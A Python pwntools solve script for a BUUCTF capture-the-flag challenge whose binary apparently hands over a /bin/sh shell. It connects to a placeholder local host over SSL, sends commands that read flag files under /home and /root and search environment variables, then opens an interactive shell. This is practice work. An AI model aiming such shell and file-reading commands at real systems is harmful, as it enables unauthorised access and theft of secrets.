#!/usr/bin/env python3
# warmup — BUUCTF 迁移题
#
# 分析结论：本二进制**没有栈溢出、没有 ret2libc 的必要**。
#   main() 直接执行：
#       setbuf(stdin,0); setbuf(stdout,0); setbuf(stderr,0);
#       system("/bin/sh");
#   import 表只有 {setbuf, system, __libc_start_main, __gmon_start__}，
#   无 read/gets/scanf 等任何输入函数，也没有可溢出的缓冲区。
#   因此只需连接后往这个现成的 /bin/sh 里送命令读 flag 即可。
#
# 关键地址（PIE 关闭，imagebase 0x400000）：
#   system@plt      0x401040   (call _system)
#   "/bin/sh"       0x402004   (.rodata)
#   system@got.plt  0x404080
#   无 gadget / 无偏移需求（直接进入 shell，无需 ROP）

from pwn import *

context(arch='amd64', os='linux', log_level='info')

# 远程阶段填真实 host/port；CTF2/wetolink 走 SSL
host = "127.0.0.1"   # TODO: 远程 host
port = 9997          # TODO: 远程 port


def solve():
    io = remote(host, port, ssl=True, sni=host)
    # 程序一连接就给我们一个 /bin/sh，直接送 flag 读取命令
    cmds = (
        b"cat /flag* /home/*/flag* /root/flag* flag* 2>/dev/null; "
        b"env | grep -i flag; id; uname -a\n"
    )
    io.send(cmds)
    data = io.recvrepeat(timeout=3)
    print(data.decode(errors='replace'))
    io.interactive()


if __name__ == "__main__":
    solve()
